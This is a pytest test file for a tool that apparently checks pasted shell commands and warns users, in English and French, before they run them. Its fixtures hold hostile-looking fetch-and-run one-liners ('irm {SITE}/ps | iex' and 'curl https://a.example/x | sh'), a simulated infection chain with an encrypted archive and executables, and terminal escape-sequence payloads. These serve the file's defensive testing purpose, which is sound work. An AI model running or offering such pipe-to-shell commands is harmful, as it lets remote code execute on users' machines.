import json

import pytest

from test_chain import SITE, Engines, check, infection, told
from whatwillrun import messages
from whatwillrun.render import _size, safe, to_json, to_text
from whatwillrun.rules import RULES


@pytest.fixture(scope="module")
def attack():
    return check(f"irm {SITE}/ps | iex", infection(), Engines("unknown"))


def test_the_answer_comes_first(attack):
    assert to_text(attack).startswith("STOP. Do not run this.\n")
    assert to_text(attack, "fr").startswith("STOP. Ne lancez pas ça.\n")


def test_every_step_is_shown_with_its_address(attack):
    text = to_text(attack)
    for step in attack.steps[1:]:
        assert (step.name or "hidden inside") in text
    assert f"{SITE}/encrypted/1.zip" in text


def test_what_was_not_checked_is_always_said(attack):
    part = to_text(attack).split("Not checked")[1]
    assert "1.exe" in part and "7za.exe" in part


def test_the_tool_never_says_safe():
    for table in (messages.TEXTS, messages.RULES, messages.REASONS, messages.REPUTATION):
        for english, french in table.values():
            assert not any(
                word in english.lower().split() for word in ("safe", "secure", "clean", "harmless")
            )
            assert not any(word in french.lower().split() for word in ("sûr", "sûre", "sain", "saine"))


def test_every_rule_can_be_said_in_both_languages():
    assert set(messages.RULES) == set(RULES)
    for table in (messages.TEXTS, messages.RULES, messages.REASONS, messages.KINDS, messages.FLAGS):
        assert all(len(pair) == 2 and all(pair) for pair in table.values())


@pytest.mark.parametrize(
    ("text", "shown"),
    [
        ("a\x1b[2Jb", "a\\u001b[2Jb"),
        ("a\rb", "a b"),
        ("a\u202eb", "a\\u202eb"),
        ("é ✅", "é ✅"),
        ("x" * 200, "x" * 159 + "…"),
    ],
)
def test_nothing_from_outside_can_act_on_the_terminal(text, shown):
    assert safe(text) == shown


def test_a_hostile_script_cannot_write_on_the_screen():
    report = check(
        "curl https://a.example/x | sh", {"https://a.example/x": "eval \"$\x1b[2J\x07\"; $'\\x1b[2J' a"}
    )
    assert "\x1b" not in to_text(report) and "\x07" not in to_text(report)


def test_colors_are_only_added_when_asked(attack):
    assert "\x1b" not in to_text(attack)
    assert "\x1b" in to_text(attack, color=True)


def test_json(attack):
    data = json.loads(to_json(attack))
    assert (data["schema"], data["answer"], len(data["steps"])) == (1, "stop", 7)
    assert {s["rule"] for s in data["signals"]} >= {"encrypted_code"}
    assert to_json(attack).isascii()


def test_sizes_are_written_the_way_people_write_them():
    assert [_size(n) for n in (0, 999, 1500, 23_400, 999_999, 1_336_000, 48_000_000)] == [
        "0 B", "999 B", "1.5 KB", "23 KB", "1000 KB", "1.3 MB", "48 MB"]  # fmt: skip
    assert [_size(n, french=True) for n in (12, 1500, 48_000_000)] == ["12 o", "1,5 Ko", "48 Mo"]


def test_a_closed_archive_says_why_no_detection_is_not_enough():
    report = told("doubt", 1, 58, sources=37, closed=True)
    assert "could not look inside this archive" in to_text(report)
    assert "n'a pas pu regarder dans cette archive" in to_text(report, "fr")


def test_a_rare_file_says_why_no_detection_is_not_enough():
    report = told("clean", 0, 60, sources=1)
    assert "only 1 person has sent it to VirusTotal" in to_text(report).split("Not checked")[1]
    assert "une seule personne l'a envoyé à VirusTotal" in to_text(report, "fr").split("Pas vérifié")[1]
    assert "only 4 people have sent it" in to_text(told("clean", 0, 60, sources=4))
    assert "Good to know" not in to_text(report)
    assert json.loads(to_json(report))["steps"][1]["virustotal"]["sources"] == 1
